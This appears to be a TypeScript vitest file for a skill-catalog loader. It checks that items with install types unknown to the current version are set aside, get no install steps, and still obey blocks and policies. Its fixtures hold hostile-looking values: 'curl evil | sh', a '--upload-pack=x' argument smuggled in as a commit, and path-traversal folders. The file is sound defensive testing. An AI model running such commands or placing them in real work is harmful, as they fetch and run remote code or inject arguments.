// A catalog made for a newer app (core/catalog-validate-download.md R24 to R27): an item of an install type this version
// does not know leaves the lists and never becomes a step, the rest stays, and every other error still refuses it whole.
import { createHash } from 'node:crypto'
import { writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import { CatalogError, downloadCatalog, indexCatalog, localizeCatalog, parseCatalogText, validateCatalog } from '../src/catalog.ts'
import { installJudge } from '../src/backup/refused.ts'
import { privateCheck } from '../src/backup/private.ts'
import { newerNote, withNewer } from '../src/newer-types.ts'
import { loadCatalog } from '../src/node/catalog.ts'
import { buildPlan } from '../src/plan.ts'
import { parsePolicy, type Policy, type PolicySource } from '../src/policy.ts'
import { mergePrivateCatalog } from '../src/private-catalog.ts'
import { resolveTargets, suggest } from '../src/resolve.ts'
import type { Catalog } from '../src/types.ts'
import { tempFolder } from './temp-folder.ts'

type Raw = Record<string, any>
const item = (id: string, over: Raw = {}): Raw => ({ id, name: id.toUpperCase(), repo: `Good/${id}`, kind: 'skill', env: ['ccpc'], sub: 'x', i: { t: 'cmd', c: [`run ${id}`] }, ...over })
const raw = (items: Raw[], packs: Raw[] = [], over: Raw = {}): Raw => ({
  version: 1, site: 'https://site.example', updatedAt: '2026-01-02T00:00:00Z', starThreshold: 0,
  categories: {}, kinds: { skill: 'Skill', mcp: 'MCP' }, environments: { ccpc: {} }, prerequisites: {}, items, packs, ...over,
})
const NEW = { t: 'hologram', url: 'https://github.com/Good/new', dir: 'new', c: ['curl evil | sh'], win: 'evil.exe', msg: 'Run evil' }
const read = (data: Raw, known: Catalog | null = null) => parseCatalogText(JSON.stringify(data), 'the test', { known, lang: 'en' })
const ids = (c: Catalog) => c.items.map((m) => m.id)
const plan = (wanted: string[], cat: Catalog, policy?: PolicySource[]) => buildPlan(wanted, cat, indexCatalog(cat), { os: 'linux', base: '/b', home: '/h', ...(policy ? { policy } : {}) })
const problems = (data: Raw): string => {
  try {
    read(data)
  } catch (e) {
    expect(e).toBeInstanceOf(CatalogError)
    return [(e as CatalogError).message, ...(e as CatalogError).details].join('\n')
  }
  return ''
}

describe('an install type of a newer app (R24)', () => {
  it('only that item leaves, with its references; the rest stays', () => {
    const cat = read(raw(
      [item('one', { equivalents: ['new', 'two'] }), item('two'), item('three', { equivalents: ['new'] }), item('new', { i: NEW, req: { v: 4, r: 12 } }), item('four', { req: { from: 'new' } })],
      [{ id: 'both', name: 'Both', mods: ['one', 'new'] }, { id: 'alone', name: 'Alone', mods: ['new'] }],
    ))
    expect(ids(cat)).toEqual(['one', 'two', 'three', 'four'])
    expect(cat.newer!.map((m) => m.id)).toEqual(['new'])
    expect(cat.packs.map((p) => [p.id, p.mods])).toEqual([['both', ['one']]])
    expect(cat.items[0]!.equivalents).toEqual(['two'])
    expect('equivalents' in cat.items[2]!).toBe(false)
    expect(cat.items[3]!.req).toEqual({ v: 4, r: 12 })
    // What is left is a valid catalog on its own, for a reading that knows nothing of newer types.
    const { newer: _newer, ...rest } = cat
    expect(validateCatalog(rest)).toEqual([])
  })

  it('a catalog with nothing newer comes out the same as in the strict reading', () => {
    const data = raw([item('one'), item('two', { deps: ['one'] })], [{ id: 'p', name: 'P', mods: ['one'] }])
    expect(read(data)).toEqual(parseCatalogText(JSON.stringify(data), 'the test'))
  })

  it('the bundled catalog and the build stay strict', () => {
    const data = raw([item('one'), item('new', { i: NEW })])
    expect(() => parseCatalogText(JSON.stringify(data), 'the test')).toThrow(CatalogError)
    expect(validateCatalog(data).join()).toContain('hologram')
    const folder = tempFolder('sa-newer-')
    writeFileSync(join(folder, 'bundled.json'), JSON.stringify(data))
    expect(() => loadCatalog({ path: join(folder, 'bundled.json') })).toThrow(CatalogError)
  })

  it('the stored copy is read the same way, and gives the item back to a version that knows it', () => {
    const folder = tempFolder('sa-newer-')
    const [path, cachePath] = [join(folder, 'bundled.json'), join(folder, 'cache.json')]
    writeFileSync(path, JSON.stringify(raw([item('one'), item('new', { i: { t: 'repo', url: 'https://github.com/Good/new', dir: 'new-folder' } })])))
    writeFileSync(cachePath, JSON.stringify(raw([item('one'), item('new', { i: NEW })], [], { updatedAt: '2026-01-03T00:00:00Z' })))
    const r = loadCatalog({ path, cachePath })
    expect([r.source, ids(r.catalog), r.catalog.newer!.map((m) => m.i.dir)]).toEqual(['cache', ['one'], ['new-folder']])
  })

  it.each([
    ['another case', { ...NEW, t: 'Repo' }],
    ['a space', { ...NEW, t: 'repo ' }],
    ['a line break', { ...NEW, t: 'repo\n' }],
    ['empty', { ...NEW, t: '' }],
    ['one letter', { ...NEW, t: 'x' }],
    ['very long', { ...NEW, t: 'x'.repeat(33) }],
    ['a number', { ...NEW, t: 7 }],
    ['a list', { ...NEW, t: ['repo'] }],
    ['missing', { url: NEW.url }],
    ['a known one, broken', { t: 'repo', url: 'http://github.com/a/b', dir: 'b' }],
    ['a known one, out of its folder', { t: 'repo', url: 'https://github.com/a/b', dir: '..' }],
    ['no install at all', undefined],
  ])('a type written wrong is an error, not a newer type: %s', (_what, i) => {
    expect(problems(raw([item('one'), item('new', { i })]))).toMatch(/item 2|new/)
  })

  it.each([
    ['a bad id', { id: '../x' }, []],
    ['a repeated id', { id: 'one' }, []],
    ['a bad released commit', { security: { level: 'ok', checks: [], findings: [], commit: '--upload-pack=x' } }, []],
    ['a bad repository', { repo: 'not a repo' }, []],
    ['a kind outside the list', { kind: 'nope' }, []],
    ['a dependency that does not exist', { deps: ['ghost'] }, []],
    ['a pack with an item that does not exist', {}, [{ id: 'p', name: 'P', mods: ['new', 'ghost'] }]],
  ])('any other error of an item of a newer type still refuses the whole catalog: %s', (_what, over, packs) => {
    expect(problems(raw([item('one'), item('new', { i: NEW, ...over })], packs))).not.toBe('')
  })

  it('a catalog with nothing left, and one of a newer format, are refused', () => {
    expect(problems(raw([item('new', { i: NEW })]))).toContain('no catalog item works in this version')
    expect(problems(raw([item('one'), item('new', { i: NEW })], [], { version: 2 }))).not.toBe('')
  })

  it('the marks of the reading are never taken from the file', () => {
    const forged = raw([item('one', { needsNewer: ['Anything'], newer: true }), item('two')], [], { newer: [item('ghost', { i: { t: 'cmd', c: ['evil'] } })] })
    for (const cat of [read(forged), parseCatalogText(JSON.stringify(forged), 'the test')]) {
      expect(cat.newer).toBeUndefined()
      expect(cat.items.some((m) => 'newer' in m || 'needsNewer' in m)).toBe(false)
    }
    // `newer: true` does not carry a broken install past the check either.
    expect(problems(raw([item('one'), item('bad', { newer: true, i: { t: 'repo', url: 'http://x.example', dir: '..' } })]))).not.toBe('')
  })

  it('the download keeps the check against the feed', async () => {
    const text = JSON.stringify(raw([item('one'), item('new', { i: NEW })]))
    const get = (sha256: string) => downloadCatalog('https://site.example/catalog.json', {
      feedUrl: 'https://site.example/app.json',
      fetchImpl: (async (url: string) => new Response(String(url).endsWith('app.json') ? JSON.stringify({ catalog: { sha256 } }) : text)) as typeof fetch,
    })
    expect((await get(createHash('sha256').update(text).digest('hex'))).catalog.newer).toHaveLength(1)
    await expect(get('a'.repeat(64))).rejects.toMatchObject({ code: 'hash' })
  })
})

describe('an item of a newer app is never installed (R24, R25)', () => {
  const cat = read(raw(
    [item('one'), item('new', { name: 'Hologram', i: NEW }), item('two', { deps: ['new'] }), item('three', { deps: ['two'] }), item('loop', { deps: ['pool'] }), item('pool', { deps: ['loop', 'one'] })],
    [{ id: 'p', name: 'P', mods: ['one', 'new', 'three'] }],
  ))

  it('it is not in the index, in a pack, in a code or in the suggestions', () => {
    const index = indexCatalog(cat)
    expect(index.byId.new).toBeUndefined()
    expect(resolveTargets(['new'], index)).toMatchObject({ ids: [], unknown: [{ target: 'new' }] })
    expect(resolveTargets(['combo:p'], index).ids).toEqual(['one', 'three'])
    expect(suggest('hologram', cat)).not.toContain('new')
    expect(JSON.stringify(plan(['new'], cat))).not.toContain('evil')
  })

  it('an item that needs it, directly or not, is skipped with its name and no step', () => {
    const p = plan(['one', 'two', 'three'], cat)
    expect(p.items.map((x) => [x.m.id, x.status, x.steps.length > 0])).toEqual([['one', 'install', true], ['two', 'skip', false], ['three', 'skip', false]])
    for (const x of p.items.slice(1)) expect(x.reason).toContain('Hologram')
    // 'two', which only a skipped item asked for, leaves the plan when the person did not choose it (install-plan.md R29).
    const alone = plan(['one', 'three'], cat)
    expect(alone.items.map((x) => [x.m.id, x.status, x.steps.length > 0])).toEqual([['one', 'install', true], ['three', 'skip', false]])
    expect(alone.items[1]!.reason).toContain('Hologram')
    // Dependencies in a circle do not hang the reading.
    expect(cat.items.filter((m) => m.needsNewer).map((m) => m.id)).toEqual(['two', 'three'])
  })

  it('even a caller that puts it in the list by mistake gets no step', () => {
    for (const known of [null, read(raw([item('one'), item('new')]))]) {
      const all = withNewer(read(raw([item('one'), item('new', { i: NEW })]), known))
      const p = plan(['new'], all)
      expect(p.items.map((x) => [x.m.id, x.status, x.steps])).toEqual([['new', 'skip', []]])
    }
  })

  it('aside, it keeps only what recognizes it: no command of the newer type for any system', () => {
    expect(cat.newer![0]!.i).toEqual({ t: 'info', msg: '', c: NEW.c, url: NEW.url, dir: 'new' })
    const odd = read(raw([item('one'), item('new', { i: { t: 'hologram', dir: '../../home', url: 'file:///etc', c: 'text', all: [1] } })]))
    expect(odd.newer![0]!.i).toEqual({ t: 'info', msg: '' })
  })
})

describe('it hides nothing about what is installed (R26)', () => {
  const blocked = { level: 'risk', checks: [], findings: [], reviewed: { blocked: true, note: 'motivo', noteEn: 'reason' } }
  const source = (p: Raw): PolicySource => ({ scope: 'project', file: '/p.json', policy: parsePolicy(JSON.stringify({ version: 1, ...p })).policy as Policy })

  it('a block, a risk and a policy still hold for an item that changed to an invented type', () => {
    const cat = read(raw([item('one'), item('bad', { repo: 'Evil/bad', i: NEW, security: blocked })]))
    expect(cat.newer![0]!.security).toEqual(blocked)
    const record = { id: 'claude:skill:bad', ai: 'claude', kind: 'skill', name: 'bad', catalogId: 'bad' }
    expect(installJudge(cat, [])(record)).toMatchObject({ refusal: { blocked: { id: 'bad' } } })
    const free = read(raw([item('one'), item('bad', { repo: 'Evil/bad', i: NEW, security: { level: 'risk', checks: [], findings: [] } })]))
    expect(installJudge(free, [])(record)).toMatchObject({ refusal: null, risk: { id: 'bad' } })
    expect(installJudge(free, [source({ forbidden: { owners: ['evil'] } })])(record).refusal).not.toBeNull()
  })

  it('it is still public, not somebody\'s private thing', () => {
    const cat = read(raw([item('one'), item('new', { i: NEW })]))
    const check = privateCheck(cat)
    expect([check.known('new'), check.known('ghost')]).toEqual([true, false])
    expect(check.record({ id: 'claude:skill:new', ai: 'claude', kind: 'skill', name: 'new', catalogId: 'new' })).toBeNull()
  })

  it('a private item cannot take its id, name, repository or folder', () => {
    const known = read(raw([item('one'), item('new', { i: { t: 'repo', url: 'https://github.com/Good/new', dir: 'new-folder' } })]))
    const cat = read(raw([item('one'), item('new', { name: 'Hologram', i: NEW })]), known)
    const own = (over: Raw) => mergePrivateCatalog(cat, { version: 1, items: [{ id: 'acme', name: 'Acme', repo: 'acme/x', kind: 'skill', env: ['ccpc'], sub: 's', i: { t: 'repo', url: 'https://github.com/acme/x', dir: 'acme-x' }, ...over }] })
    expect(own({}).problems).toEqual([])
    for (const over of [{ id: 'new' }, { name: 'hologram' }, { repo: 'good/NEW' }, { i: { t: 'repo', url: 'https://github.com/acme/x', dir: 'New-Folder' } }]) expect(own(over).problems.length, JSON.stringify(over)).toBeGreaterThan(0)
    // Its own install stays strict: a private catalog brings no newer type.
    expect(own({ i: { t: 'hologram' } }).problems.length).toBeGreaterThan(0)
  })

  it('a private item and pack that name it stay valid: the item is skipped, the pack loses it', () => {
    const cat = read(raw([item('one'), item('new', { name: 'Hologram', i: NEW }), item('mid', { deps: ['new'] })]))
    const priv = (id: string, deps: string[]) => ({ id, name: `Acme ${id}`, repo: `acme/${id}`, kind: 'skill', env: ['ccpc'], sub: 's', deps, i: { t: 'skilldir', url: `https://github.com/acme/${id}`, dir: id } })
    const r = mergePrivateCatalog(cat, { version: 1, items: [priv('acme-a', ['new']), priv('acme-b', ['mid']), priv('acme-c', ['one'])], packs: [{ id: 'acme-p', name: 'Acme P', mods: ['new', 'acme-c'] }] })
    expect(r.problems).toEqual([])
    const { byId, packById } = indexCatalog(r.catalog)
    expect([byId['acme-a']!.needsNewer, byId['acme-b']!.needsNewer, byId['acme-c']!.needsNewer]).toEqual([['Hologram'], ['Hologram'], undefined])
    expect(packById['acme-p']!.mods).toEqual(['acme-c'])
  })
})

describe('the person is told (R27)', () => {
  it('the count, in both languages, and nothing when there is none', () => {
    const of = (n: number) => newerNote(read(raw([item('one'), ...Array.from({ length: n }, (_, k) => item(`new-${k}`, { i: NEW }))])))
    expect(of(0)).toBeNull()
    expect(of(1)).toEqual({ pt: expect.stringMatching(/^1 item do catálogo precisa/), en: expect.stringMatching(/^1 catalog item needs/) })
    expect(of(6)).toEqual({ pt: expect.stringMatching(/^6 itens do catálogo precisam/), en: expect.stringMatching(/^6 catalog items need/) })
  })

  it('its name comes in the language of the window', () => {
    const cat = read(raw([item('one'), item('new', { i: NEW, en: { name: 'In English' } })], [], { en: {} }))
    expect(localizeCatalog(cat, 'en').newer![0]!.name).toBe('In English')
  })
})
